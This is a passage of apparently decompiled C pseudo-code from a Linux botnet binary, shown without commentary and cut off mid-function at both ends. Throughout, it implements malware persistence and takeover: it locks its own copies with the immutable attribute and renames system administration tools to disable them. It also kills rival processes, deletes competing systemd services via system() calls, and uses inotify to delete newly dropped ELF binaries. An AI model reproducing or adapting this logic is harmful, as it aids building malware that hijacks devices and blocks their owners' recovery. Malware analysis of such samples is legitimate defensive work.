      local_40.sa_data[7] = '\0';
      local_40.sa_data[8] = '\0';
      local_40.sa_data[9] = '\0';
      local_40.sa_data[10] = '\0';
      local_40.sa_data[0xb] = '\0';
      local_40.sa_data[0xc] = '\0';
      local_40.sa_data[0xd] = '\0';
      local_40.sa_data[0] = '\0';
      local_40.sa_data[1] = '\0';
      local_40.sa_family = 2;
      local_40.sa_data._0_2_ = htons(param_2);
      __len = 0x10;
    }
    bind(__fd,&local_40,__len);
  }
  return;
}

// ---- unlock_immutable @ 0002e574 ----

void unlock_immutable(char *param_1)

{
  int iVar1;
  uint local_18 [2];
  int local_10;
  uint *local_c;
  
  local_10 = open(param_1,0);
  local_18[0] = 0;
  if (-1 < local_10) {
    local_c = local_18;
    iVar1 = ioctl(local_10,0x40046601);
    if (iVar1 == 0) {
      local_18[0] = local_18[0] & 0xffffffcf;
      ioctl(local_10,0x80046602,local_c);
    }
    (*(code *)PTR_close_0008fecc)(local_10);
  }
  return;
}

// ---- lock_immutable @ 0002e61c ----

void lock_immutable(char *param_1)

{
  int iVar1;
  uint local_18 [2];
  int local_10;
  uint *local_c;
  
  local_10 = open(param_1,0);
  local_18[0] = 0;
  if (-1 < local_10) {
    local_c = local_18;
    iVar1 = ioctl(local_10,0x40046601);
    if (iVar1 == 0) {
      local_18[0] = local_18[0] | 0x30;
      ioctl(local_10,0x80046602,local_c);
    }
    (*(code *)PTR_close_0008fecc)(local_10);
  }
  return;
}

// ---- read_comm_by_pid @ 0002e6c0 ----

int read_comm_by_pid(undefined4 param_1,undefined1 *param_2,int param_3)

{
  int iVar1;
  char acStack_58 [64];
  char *local_18;
  
  local_18 = acStack_58;
  snprintf(local_18,0x40,PTR_DAT_0008ffd0 + -0x7738,param_1);
  local_18 = (char *)open(local_18,0);
  iVar1 = 0;
  if (-1 < (int)local_18) {
    iVar1 = (*(code *)PTR_read_0008ffb4)(local_18,param_2,param_3 + -1);
    (*(code *)PTR_close_0008fecc)(local_18);
    if (iVar1 < 1) {
      *param_2 = 0;
      iVar1 = 0;
    }
    else {
      if (param_2[iVar1 + -1] == '\n') {
        iVar1 = iVar1 + -1;
      }
      param_2[iVar1] = 0;
    }
  }
  return iVar1;
}

// ---- ntk_read_cmdline @ 0002e7ac ----

int ntk_read_cmdline(undefined4 param_1,char *param_2,int param_3)

{
  int iVar1;
  char *pcVar2;
  char acStack_58 [64];
  char *local_18;
  
  local_18 = acStack_58;
  snprintf(local_18,0x40,PTR_DAT_0008ffd0 + -0x7728,param_1);
  local_18 = (char *)open(local_18,0);
  if (-1 < (int)local_18) {
    iVar1 = (*(code *)PTR_read_0008ffb4)(local_18,param_2,param_3 + -1);
    (*(code *)PTR_close_0008fecc)(local_18);
    pcVar2 = param_2 + iVar1;
    if (0 < iVar1) {
      do {
        if (*param_2 == '\0') {
          *param_2 = ' ';
        }
        param_2 = param_2 + 1;
      } while (pcVar2 != param_2);
      *pcVar2 = '\0';
      return iVar1;
    }
  }
  return 0;
}

// ---- locker_restore_tools @ 0002e898 ----

void locker_restore_tools(void)

{
  int iVar1;
  int *piVar2;
  undefined *puVar3;
  char acStack_218 [516];
  
  puVar3 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x28fc;
  for (piVar2 = (int *)PTR_g_disable_tools_paths_0009014c; *piVar2 != 0; piVar2 = piVar2 + 1) {
    iVar1 = util_strlen();
    util_strcpy(acStack_218,*piVar2);
    util_strcpy(acStack_218 + iVar1,puVar3);
    iVar1 = (*(code *)PTR_access_00090028)(acStack_218,0);
    if (iVar1 == 0) {
      rename(acStack_218,(char *)*piVar2);
    }
  }
  return;
}

// ---- locker_disable_tools @ 0002e97c ----

void locker_disable_tools(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int *piVar5;
  undefined *puVar6;
  char acStack_1438 [4096];
  char acStack_438 [512];
  char acStack_238 [512];
  undefined1 auStack_38 [8];
  char *local_30;
  
  puVar6 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x28fc;
  for (piVar5 = (int *)PTR_g_disable_tools_paths_0009014c; *piVar5 != 0; piVar5 = piVar5 + 1) {
    iVar1 = util_strlen();
    iVar2 = (*(code *)PTR_access_00090028)(*piVar5,0);
    if ((iVar2 == 0) && (iVar2 = (*(code *)PTR_access_00090028)(*piVar5,1), iVar2 == 0)) {
      util_strcpy(acStack_1438,*piVar5);
      util_strcpy(acStack_1438 + iVar1,puVar6);
      rename((char *)*piVar5,acStack_1438);
    }
  }
  local_30 = getenv(PTR_DAT_0008ffd0 + -0x7714);
  if (local_30 != (char *)0x0) {
    iVar1 = util_strlen(local_30);
    if (iVar1 < 0x1000) {
      util_strcpy(acStack_1438,local_30);
      puVar6 = PTR_DAT_0008ffd0;
      iVar1 = (*(code *)PTR_strtok_r_00090154)(acStack_1438,PTR_DAT_0008ffd0 + -0x7748,auStack_38);
      local_30 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x28fc;
      while (piVar5 = (int *)PTR_g_disable_tool_names_00090158, iVar1 != 0) {
        while (*piVar5 != 0) {
          iVar2 = util_strlen(iVar1);
          iVar3 = util_strlen(*piVar5);
          if (iVar2 + iVar3 < 499) {
            util_strcpy(acStack_238,iVar1);
            iVar4 = *piVar5;
            acStack_238[iVar2] = '/';
            util_strcpy(acStack_238 + iVar2 + 1,iVar4);
            iVar4 = (*(code *)PTR_access_00090028)(acStack_238,1);
            if (iVar4 != 0) goto LAB_0002eb54;
            util_strcpy(acStack_438,acStack_238);
            util_strcpy(acStack_438 + iVar2 + iVar3 + 1,local_30);
            rename(acStack_238,acStack_438);
            piVar5 = piVar5 + 1;
          }
          else {
LAB_0002eb54:
            piVar5 = piVar5 + 1;
          }
        }
        iVar1 = (*(code *)PTR_strtok_r_00090154)(0,puVar6 + -0x7748);
      }
    }
  }
  return;
}

// ---- ntk_ppid @ 0002ec58 ----

int ntk_ppid(undefined4 param_1)

{
  char *pcVar1;
  int iVar2;
  char *__nptr;
  undefined1 auStack_258 [512];
  char acStack_58 [64];
  char *local_18;
  
  local_18 = acStack_58;
  snprintf(local_18,0x40,PTR_DAT_0008ffd0 + -0x770c,param_1);
  local_18 = (char *)open(local_18,0);
  if (-1 < (int)local_18) {
    iVar2 = (*(code *)PTR_read_0008ffb4)(local_18,auStack_258,0x1ff);
    (*(code *)PTR_close_0008fecc)(local_18);
    if (0 < iVar2) {
      auStack_258[iVar2] = 0;
      __nptr = (char *)(*(code *)PTR_strrchr_0009015c)(auStack_258,0x29);
      if (__nptr != (char *)0x0) {
        do {
          pcVar1 = __nptr;
          __nptr = pcVar1 + 1;
        } while (*__nptr == ' ');
        if (*__nptr != '\0') {
          for (__nptr = pcVar1 + 2; *__nptr == ' '; __nptr = __nptr + 1) {
          }
        }
        iVar2 = atoi(__nptr);
        return iVar2;
      }
    }
  }
  return 0;
}

// ---- ntk_pid_in_cmdline @ 0002ed8c ----

undefined4 ntk_pid_in_cmdline(int param_1,int param_2,undefined4 param_3)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined *puVar4;
  int iVar5;
  int iVar6;
  char acStack_40 [24];
  
  iVar1 = snprintf(acStack_40,0x18,PTR_DAT_0008ffd0 + -0x6f0c,param_3);
  iVar5 = 0;
  puVar4 = PTR_DAT_0008ffd0 + -0x76fc;
LAB_0002ee0c:
  do {
    if (param_2 <= iVar5) {
      return 0;
    }
    iVar2 = util_memsearch(param_1 + iVar5,param_2 - iVar5,acStack_40,iVar1);
    iVar3 = iVar5 + iVar2;
    if (iVar2 == -1) {
      return 0;
    }
    iVar2 = 0x20;
    if (0 < iVar3) {
      iVar2 = (int)*(char *)(param_1 + iVar3 + -1);
    }
    iVar5 = iVar1 + iVar3;
    if (param_2 <= iVar5) {
      iVar6 = 0x20;
      if (iVar3 == 0) {
        return 1;
      }
LAB_0002ee94:
      iVar2 = (*(code *)PTR_strchr_00090018)(puVar4,iVar2);
      if (iVar2 == 0) goto LAB_0002ee0c;
      if (param_2 <= iVar5) {
        return 1;
      }
    }
    else {
      iVar6 = (int)*(char *)(param_1 + iVar5);
      if (iVar3 != 0) goto LAB_0002ee94;
    }
    iVar2 = (*(code *)PTR_strchr_00090018)(puVar4,iVar6);
    if (iVar2 != 0) {
      return 1;
    }
  } while( true );
}

// ---- ntk_copy_file @ 0002eeec ----

int ntk_copy_file(char *param_1,char *param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  undefined1 auStack_1020 [4096];
  
  iVar1 = open(param_1,0);
  if (-1 < iVar1) {
    unlock_immutable(param_2);
    iVar2 = open(param_2,0x301,0x1ed);
    iVar5 = 1;
    if (iVar2 < 0) {
      (*(code *)PTR_close_0008fecc)(iVar1);
      return 0;
    }
LAB_0002eff8:
    iVar4 = (*(code *)PTR_read_0008ffb4)(iVar1,auStack_1020,0x1000);
    if (0 < iVar4) {
      iVar6 = 0;
      do {
        iVar3 = (*(code *)PTR_write_0008ffc4)(iVar2,auStack_1020 + iVar6,iVar4 - iVar6);
        if (iVar3 < 1) {
          iVar5 = 0;
          break;
        }
        iVar6 = iVar6 + iVar3;
      } while (iVar6 < iVar4);
      goto LAB_0002eff8;
    }
    (*(code *)PTR_close_0008fecc)(iVar1);
    (*(code *)PTR_close_0008fecc)(iVar2);
    if (iVar5 != 0) {
      chmod(param_2,0x1ed);
      lock_immutable(param_2);
      return iVar5;
    }
  }
  return 0;
}

// ---- nd_run3 @ 0002f088 ----

void nd_run3(char *param_1,undefined4 param_2,undefined4 param_3)

{
  __pid_t __pid;
  int iVar1;
  __pid_t _Var2;
  int aiStack_28 [2];
  int local_20;
  
  __pid = fork();
  if (__pid == 0) {
    iVar1 = open(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b80,1);
    if (-1 < iVar1) {
      local_20 = iVar1;
      (*(code *)PTR_dup2_0008fec8)(iVar1,1);
      (*(code *)PTR_dup2_0008fec8)(local_20,2);
      (*(code *)PTR_close_0008fecc)(local_20);
    }
    execlp(param_1,param_1,param_2,param_3,0);
    (*(code *)PTR__exit_0008ff20)(0x7f);
    return;
  }
  if (0 < __pid) {
    iVar1 = 8;
    do {
      _Var2 = waitpid(__pid,aiStack_28,1);
      if (_Var2 == __pid) {
        return;
      }
      iVar1 = iVar1 + -1;
      (*(code *)PTR_sleep_0008ff14)(1);
    } while (iVar1 != 0);
    kill(__pid,9);
    waitpid(__pid,(int *)0x0,0);
  }
  return;
}

// ---- run_cmd @ 0002f1fc ----

void run_cmd(char *param_1,undefined4 param_2,undefined4 param_3)

{
  __pid_t __pid;
  int iVar1;
  __pid_t _Var2;
  int aiStack_28 [2];
  int local_20;
  
  __pid = fork();
  if (__pid == 0) {
    iVar1 = open(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b80,2);
    if (iVar1 != -1) {
      local_20 = iVar1;
      (*(code *)PTR_dup2_0008fec8)(iVar1,0);
      (*(code *)PTR_dup2_0008fec8)(local_20,1);
      (*(code *)PTR_dup2_0008fec8)(local_20,2);
      (*(code *)PTR_close_0008fecc)(local_20);
    }
    execlp(param_1,param_1,param_2,param_3,0);
    (*(code *)PTR__exit_0008ff20)(1);
    return;
  }
  if (0 < __pid) {
    iVar1 = 8;
    while( true ) {
      _Var2 = waitpid(__pid,aiStack_28,1);
      if ((__pid == _Var2) || (_Var2 == -1)) break;
      iVar1 = iVar1 + -1;
      (*(code *)PTR_sleep_0008ff14)(1);
      if (iVar1 == 0) {
        kill(__pid,9);
        waitpid(__pid,(int *)0x0,0);
        return;
      }
    }
  }
  return;
}

// ---- nd_ensure_dir @ 0002f3b4 ----

void nd_ensure_dir(char *param_1)

{
  int iVar1;
  undefined1 auStack_a8 [24];
  uint local_90;
  
  iVar1 = __stat_time64(param_1,auStack_a8);
  if ((iVar1 != 0) || ((local_90 & 0xf000) != 0x4000)) {
    mkdir(param_1,0x1ed);
  }
  return;
}

// ---- nd_parent_of @ 0002f420 ----

void nd_parent_of(undefined4 param_1)

{
  char *pcVar1;
  char acStack_1010 [4096];
  char *local_10;
  
  local_10 = acStack_1010;
  snprintf(local_10,0x1000,PTR_DAT_0008ffd0 + -0x5494,param_1);
  pcVar1 = (char *)(*(code *)PTR_strrchr_0009015c)(local_10,0x2f);
  if ((pcVar1 != (char *)0x0) && (local_10 != pcVar1)) {
    *pcVar1 = '\0';
    nd_ensure_dir();
  }
  return;
}

// ---- nd_write @ 0002f4b0 ----

void nd_write(char *param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 uVar2;
  
  nd_parent_of();
  unlock_immutable(param_1);
  iVar1 = open(param_1,0x301,0x1a4);
  if (-1 < iVar1) {
    uVar2 = (*(code *)PTR_strlen_0008ff0c)(param_2);
    (*(code *)PTR_write_0008ffc4)(iVar1,param_2,uVar2);
    (*(code *)PTR_close_0008fecc)(iVar1);
    return;
  }
  return;
}

// ---- ntk_kill_repeatedly @ 0002f584 ----

void ntk_kill_repeatedly(__pid_t param_1)

{
  int iVar1;
  int iVar2;
  char *__format;
  char acStack_58 [68];
  
  iVar2 = 5;
  __format = PTR_DAT_0008ffd0 + -0x76ec;
  do {
    kill(param_1,9);
    (*(code *)PTR_usleep_00090084)(50000);
    snprintf(acStack_58,0x40,__format,param_1);
    iVar1 = (*(code *)PTR_access_00090028)(acStack_58,0);
    iVar2 = iVar2 + -1;
    if (iVar1 != 0) {
      return;
    }
  } while (iVar2 != 0);
  return;
}

// ---- swarm_shm_init @ 0002f64c ----

void swarm_shm_init(void)

{
  undefined *puVar1;
  int iVar2;
  void *__s;
  
  puVar1 = PTR_DAT_0008ffd0;
  (*(code *)PTR_unlink_0008ffb8)(PTR_DAT_0008ffd0 + -0x76e0);
  iVar2 = open(puVar1 + -0x76e0,0x502,0x180);
  puVar1 = PTR_PTR_0008ff24;
  *(int *)(PTR_PTR_0008ff24 + -0x254) = iVar2;
  if (-1 < iVar2) {
    (*(code *)PTR_ftruncate64_0009016c)(iVar2);
    __s = mmap64((void *)0x0,0x30,3,1,*(int *)(puVar1 + -0x254),0);
    puVar1 = PTR_DAT_00090148;
    *(void **)(PTR_DAT_00090148 + -0x7d98) = __s;
    if (__s != (void *)0xffffffff) {
      memset(__s,0,0x30);
      return;
    }
    *(undefined4 *)(puVar1 + -0x7d98) = 0;
  }
  return;
}

// ---- get_self_path @ 0002f734 ----

undefined4 get_self_path(void)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  
  puVar1 = PTR_PTR_0008ff24;
  uVar3 = 1;
  if (*(int *)(PTR_PTR_0008ff24 + 0x7264) < 1) {
    iVar2 = (*(code *)PTR_readlink_0008ff90)
                      (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90,
                       PTR_PTR_0008ff24 + 0x7268,0xfff);
    if (iVar2 < 1) {
      uVar3 = 0;
    }
    else {
      puVar1[iVar2 + 0x7268] = 0;
      *(int *)(puVar1 + 0x7264) = iVar2;
    }
  }
  return uVar3;
}

// ---- is_system_path @ 0002f7bc ----

bool is_system_path(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  
  iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x76cc);
  if ((((iVar1 == -1) &&
       (iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x76c0), iVar1 == -1)) &&
      (iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x76b0), iVar1 == -1)) &&
     (((iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x76a4), iVar1 == -1 &&
       (iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x7698), iVar1 == -1)) &&
      (iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x76ac), iVar1 == -1)))) {
    iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x76a0);
    return iVar1 != -1;
  }
  return true;
}

// ---- is_suspicious_location @ 0002f900 ----

bool is_suspicious_location(undefined4 param_1,int param_2)

{
  int iVar1;
  
  if (param_2 < 1) {
    return false;
  }
  iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x7688);
  if ((((iVar1 == -1) &&
       (iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x768c), iVar1 == -1)) &&
      (iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x7680), iVar1 == -1)) &&
     (((iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x7674), iVar1 == -1 &&
       (iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x7668), iVar1 == -1)) &&
      (iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x7658), iVar1 == -1)))) {
    iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x7650);
    return iVar1 != -1;
  }
  return true;
}

// ---- is_ephemeral_image @ 0002fa54 ----

bool is_ephemeral_image(undefined4 param_1,int param_2)

{
  int iVar1;
  bool bVar2;
  
  if (param_2 < 7) {
    return false;
  }
  iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x764c);
  if (iVar1 == -1) {
    if (param_2 < 9) {
      if (param_2 < 8) {
        return false;
      }
    }
    else {
      iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x7680);
      if (iVar1 != -1) goto LAB_0002fab8;
    }
    iVar1 = util_stristr(param_1,param_2,PTR_DAT_0008ffd0 + -0x7644);
    bVar2 = iVar1 != -1;
  }
  else {
LAB_0002fab8:
    bVar2 = true;
  }
  return bVar2;
}

// ---- scan_rogue_systemd_services @ 0002fb38 ----

void scan_rogue_systemd_services(void)

{
  undefined *puVar1;
  DIR *__dirp;
  dirent64 *pdVar2;
  int iVar3;
  char *__s;
  size_t sVar4;
  char *pcVar5;
  undefined1 auStack_1630 [4096];
  char acStack_630 [512];
  char local_430 [512];
  char acStack_230 [512];
  char *local_30;
  
  __dirp = opendir(PTR_DAT_0008ffd0 + -0x7638);
  puVar1 = PTR_DAT_0008ffd0;
  if (__dirp == (DIR *)0x0) {
    return;
  }
  do {
    do {
      do {
        do {
          do {
            do {
              pdVar2 = readdir64(__dirp);
              if (pdVar2 == (dirent64 *)0x0) {
                closedir(__dirp);
                return;
              }
              pcVar5 = pdVar2->d_name;
            } while (pdVar2->d_name[0] == '.');
            iVar3 = (*(code *)PTR_strstr_0008ff98)(pcVar5,puVar1 + -0x6d48);
          } while (iVar3 == 0);
          snprintf(acStack_230,0x200,PTR_DAT_0008ffd0 + -0x7624,pcVar5);
          iVar3 = slurp_file(acStack_230,auStack_1630,0xfff);
        } while (iVar3 < 1);
        auStack_1630[iVar3] = 0;
        __s = (char *)(*(code *)PTR_strstr_0008ff98)(auStack_1630,PTR_DAT_0008ffd0 + -0x760c);
      } while (__s == (char *)0x0);
      local_430[0] = '\0';
      local_430[1] = '\0';
      local_430[2] = '\0';
      local_430[3] = '\0';
      memset(local_430 + 4,0,0x1fc);
      iVar3 = sscanf(__s,PTR_DAT_0008ffd0 + -0x7600,local_430);
    } while (iVar3 != 1);
    sVar4 = strlen(local_430);
    iVar3 = is_malware_exe(local_430,sVar4);
    if (iVar3 != 0) goto LAB_0002fcf4;
    sVar4 = strlen(local_430);
    iVar3 = is_suspicious_location(local_430,sVar4);
    if (iVar3 != 0) goto LAB_0002fcf4;
    sVar4 = strlen(local_430);
    iVar3 = is_ephemeral_image(local_430,sVar4);
    if (iVar3 != 0) {
LAB_0002fcf4:
      local_30 = acStack_630;
      snprintf(local_30,0x200,PTR_DAT_0008ffd0 + -0x75f0,pcVar5);
      system(local_30);
      snprintf(local_30,0x200,PTR_DAT_0008ffd0 + -0x75dc,pcVar5);
      system(local_30);
      unlock_immutable(acStack_230);
      (*(code *)PTR_unlink_0008ffb8)(acStack_230);
    }
  } while( true );
}

// ---- ntk_black_match @ 0002fe48 ----

undefined4 ntk_black_match(char *param_1,int *param_2)

{
  size_t sVar1;
  int iVar2;
  
  if (*param_1 == '\0') {
    return 0;
  }
  sVar1 = strlen(param_1);
  do {
    if (*param_2 == 0) {
      return 0;
    }
    iVar2 = util_stristr(param_1,sVar1);
    param_2 = param_2 + 1;
  } while (iVar2 == -1);
  return 1;
}

// ---- should_delete_filename @ 0002fef8 ----

undefined4 should_delete_filename(char *param_1)

{
  undefined4 uVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  
  if (*param_1 == '.') {
    return 0;
  }
  uVar1 = util_strlen();
  iVar2 = util_stristr(param_1,uVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26f0);
  piVar3 = (int *)PTR_g_suspicious_sh_00090178;
  if (iVar2 != -1) {
    return 0;
  }
  do {
    piVar4 = (int *)PTR_g_keyword_tokens_0009017c;
    if (*piVar3 == 0) {
      do {
        if (*piVar4 == 0) {
          return 0;
        }
        uVar1 = util_strlen(param_1);
        iVar2 = util_stristr(param_1,uVar1,*piVar4);
        piVar4 = piVar4 + 1;
      } while (iVar2 == -1);
      return 1;
    }
    iVar2 = util_strcmp(param_1);
    piVar3 = piVar3 + 1;
  } while (iVar2 == 0);
  return 1;
}

// ---- locker_purge_rival_services @ 00030014 ----

void locker_purge_rival_services(void)

{
  DIR *pDVar1;
  dirent64 *pdVar2;
  char *pcVar3;
  int iVar4;
  undefined4 uVar5;
  int iVar6;
  char *__s;
  undefined *puVar7;
  undefined *puVar8;
  char acStack_2050 [4128];
  char acStack_1030 [4096];
  char *local_30;
  
  pDVar1 = opendir(PTR_DAT_0008ffd0 + -0x7638);
  puVar7 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
  if (pDVar1 != (DIR *)0x0) {
    puVar8 = PTR_DAT_0008ffd0 + -0x5be8;
LAB_0003007c:
    pdVar2 = readdir64(pDVar1);
    if (pdVar2 != (dirent64 *)0x0) {
      pcVar3 = pdVar2->d_name;
      if (pdVar2->d_name[0] != '.') {
        uVar5 = util_strlen(pcVar3);
        iVar6 = util_stristr(pcVar3,uVar5,puVar8);
        if (iVar6 == -1) {
          uVar5 = util_strlen(pcVar3);
          iVar6 = util_stristr(pcVar3,uVar5,puVar7 + -0x26f0);
          if (iVar6 == -1) {
            __s = acStack_1030;
            snprintf(__s,0x1000,PTR_DAT_0008ffd0 + -0x7624,pcVar3);
            iVar6 = should_delete_filename(pcVar3);
            if (iVar6 == 0) {
              uVar5 = util_strlen(pcVar3);
              iVar6 = util_stristr(pcVar3,uVar5,PTR_DAT_0008ffd0 + -0x6d48);
              if ((iVar6 == -1) || (pcVar3 = (char *)open(__s,0), pcVar3 == (char *)0xffffffff))
              goto LAB_0003007c;
              local_30 = pcVar3;
              iVar6 = (*(code *)PTR_read_0008ffb4)(pcVar3,acStack_2050,0x3ff);
              (*(code *)PTR_close_0008fecc)(local_30);
              if (iVar6 < 1) goto LAB_0003007c;
              acStack_2050[iVar6] = '\0';
              iVar4 = util_stristr(acStack_2050,iVar6,PTR_DAT_0008ffd0 + -0x760c);
              if ((iVar4 == -1) ||
                 (((iVar4 = util_stristr(acStack_2050,iVar6,PTR_DAT_0008ffd0 + -0x75b4), iVar4 == -1
                   && (iVar4 = util_stristr(acStack_2050,iVar6,PTR_DAT_0008ffd0 + -0x75b8),
                      iVar4 == -1)) &&
                  (iVar6 = util_stristr(acStack_2050,iVar6,PTR_DAT_0008ffd0 + -0x75ac), iVar6 == -1)
                  ))) goto LAB_0003007c;
            }
            else {
              (*(code *)PTR_unlink_0008ffb8)(__s);
              local_30 = acStack_2050;
              snprintf(local_30,0x1020,PTR_DAT_0008ffd0 + -0x75c4,__s);
              __s = local_30;
            }
            (*(code *)PTR_unlink_0008ffb8)(__s);
          }
        }
      }
      goto LAB_0003007c;
    }
    closedir(pDVar1);
  }
  pDVar1 = opendir(PTR_DAT_0008ffd0 + -0x75a0);
  if (pDVar1 != (DIR *)0x0) {
    puVar7 = PTR_DAT_0008ffd0 + -0x5be8;
    puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26f0;
    while (pdVar2 = readdir64(pDVar1), pdVar2 != (dirent64 *)0x0) {
      pcVar3 = pdVar2->d_name;
      if (pdVar2->d_name[0] != '.') {
        uVar5 = util_strlen(pcVar3);
        iVar6 = util_stristr(pcVar3,uVar5,puVar7);
        if (iVar6 == -1) {
          uVar5 = util_strlen(pcVar3);
          iVar6 = util_stristr(pcVar3,uVar5,puVar8);
          if (iVar6 == -1) {
            iVar6 = should_delete_filename(pcVar3);
            if (iVar6 != 0) {
              local_30 = acStack_2050;
              snprintf(acStack_2050,0x1000,PTR_DAT_0008ffd0 + -0x7594,pcVar3);
              (*(code *)PTR_unlink_0008ffb8)(local_30);
            }
          }
        }
      }
    }
    closedir(pDVar1);
    return;
  }
  return;
}

// ---- poll_inotify @ 00030478 ----

void poll_inotify(int param_1)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  char *__s1;
  int iVar4;
  char *__s;
  undefined1 *puVar5;
  char *__format;
  int *piVar6;
  undefined4 *puVar7;
  undefined1 auStack_a48 [16];
  undefined1 auStack_a38 [2032];
  char acStack_248 [512];
  char local_48;
  char local_47;
  char local_46;
  char local_45;
  code *local_40;
  char *local_3c;
  undefined *local_38;
  int local_34;
  int local_30;
  
  if (param_1 < 0) {
    return;
  }
  iVar1 = (*(code *)PTR_read_0008ffb4)(param_1,auStack_a48,0x800);
  if (0 < iVar1) {
    local_38 = PTR_DAT_0008ffd0;
    iVar4 = 0;
    local_40 = (code *)(PTR_LAB_00090124 + -0x108);
    __format = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2904;
    puVar5 = auStack_a48;
    do {
      iVar2 = *(int *)(puVar5 + 0xc);
      if (iVar2 != 0) {
        if ((*(uint *)(puVar5 + 4) & 0x40000000) == 0) {
          __s = puVar5 + 0x10;
          uVar3 = util_strlen(__s);
          iVar2 = util_stristr(__s,uVar3,local_38 + -0x7584);
          if (iVar2 == -1) {
            iVar2 = (*local_40)(__s);
            if (iVar2 == 0) {
              __s1 = strrchr(__s,0x2e);
              puVar7 = (undefined4 *)PTR_g_suspicious_ext_00090180;
              if (__s1 == (char *)0x0) goto LAB_00030560;
              do {
                if ((char *)*puVar7 == (char *)0x0) goto LAB_00030560;
                iVar2 = strcasecmp(__s1,(char *)*puVar7);
                puVar7 = puVar7 + 1;
              } while (iVar2 != 0);
            }
            local_3c = &local_48;
            for (piVar6 = (int *)PTR_g_watch_dirs_00090188; *piVar6 != 0; piVar6 = piVar6 + 1) {
              snprintf(acStack_248,0x200,__format,*piVar6,__s);
              iVar2 = (*local_40)(__s);
              if (iVar2 != 0) {
LAB_0003070c:
                (*(code *)PTR_unlink_0008ffb8)(acStack_248);
                break;
              }
              iVar2 = open(acStack_248,0);
              if (-1 < iVar2) {
                local_30 = iVar2;
                local_34 = (*(code *)PTR_read_0008ffb4)(iVar2,local_3c,4);
                (*(code *)PTR_close_0008fecc)(local_30);
                if ((((3 < local_34) && (local_48 == '\x7f')) && (local_47 == 'E')) &&
                   ((local_46 == 'L' && (local_45 == 'F')))) goto LAB_0003070c;
              }
            }
          }
        }
LAB_00030560:
        iVar2 = *(int *)(puVar5 + 0xc);
      }
      iVar4 = iVar4 + 0x10 + iVar2;
      puVar5 = auStack_a48 + iVar4;
    } while (iVar4 < iVar1);
  }
  return;
}

// ---- ntk_own_path @ 00030730 ----

undefined4 ntk_own_path(char *param_1)

{
  size_t sVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  
  if (*param_1 == '\0') {
    return 0;
  }
  sVar1 = strlen(param_1);
  if (((0 < (int)*(size_t *)(PTR_DAT_00090148 + -0x4c6c)) &&
      (*(size_t *)(PTR_DAT_00090148 + -0x4c6c) == sVar1)) &&
     (iVar2 = util_strcmp(param_1,PTR_DAT_00090148 + -0x4c68), iVar2 != 0)) {
    return 1;
  }
  if ((PTR_DAT_00090148[-0x5d94] != '\0') &&
     (iVar2 = util_strcmp(param_1,PTR_DAT_00090148 + -0x5d94), iVar2 != 0)) {
    return 1;
  }
  if ((PTR_DAT_00090148[-0x6d94] != '\0') &&
     (iVar2 = util_strcmp(param_1,PTR_DAT_00090148 + -0x6d94), iVar2 != 0)) {
    return 1;
  }
  if ((0 < *(int *)(PTR_PTR_0008ff24 + 0x7264)) &&
     (iVar2 = util_strcmp(param_1,PTR_PTR_0008ff24 + 0x7268), iVar2 != 0)) {
    return 1;
  }
  piVar3 = (int *)PTR_g_install_candidates_0009018c;
  if ((PTR_DAT_00090148[-0x7d94] != '\0') &&
     (iVar2 = util_strcmp(param_1,PTR_DAT_00090148 + -0x7d94),
     piVar3 = (int *)PTR_g_install_candidates_0009018c, iVar2 != 0)) {
    return 1;
  }
  do {
    piVar4 = (int *)PTR_g_nd_candidates_00090190;
    if (*piVar3 == 0) {
      do {
        if (*piVar4 == 0) {
          return 0;
        }
        iVar2 = util_strcmp(param_1);
        piVar4 = piVar4 + 1;
      } while (iVar2 == 0);
      return 1;
    }
    iVar2 = util_strcmp(param_1);
    piVar3 = piVar3 + 1;
  } while (iVar2 == 0);
  return 1;
}

// ---- ntk_filewatch_thread @ 00030924 ----

undefined4 ntk_filewatch_thread(void)

{
  uint __fd;
  void *pvVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  int *piVar5;
  int iVar6;
  undefined4 *puVar7;
  char *pcVar8;
  int *piVar9;
  int iVar10;
  char acStack_21e0 [24];
  uint local_21c8;
  undefined1 local_11e0 [4096];
  undefined1 auStack_1e0 [24];
  uint local_1c8;
  int aiStack_140 [32];
  int local_c0 [8];
  int local_a0 [8];
  undefined1 auStack_80 [16];
  undefined1 auStack_70 [16];
